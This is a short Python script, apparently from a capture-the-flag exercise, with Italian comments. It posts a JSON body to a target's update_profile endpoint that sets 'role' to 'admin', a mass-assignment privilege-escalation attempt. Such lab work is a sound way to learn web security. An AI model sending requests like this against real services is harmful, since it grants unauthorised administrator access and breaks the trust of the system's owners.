import requests

url = "http://target.ctf/api/update_profile"

# Dizionario che verrà convertito in JSON
json_payload = {
    "user_id": 1337,
    "role": "admin",
    "preferences": {"theme": "dark"}
}

# Uso json= invece di data=
response = requests.post(url, json=json_payload)

print(response.json()) 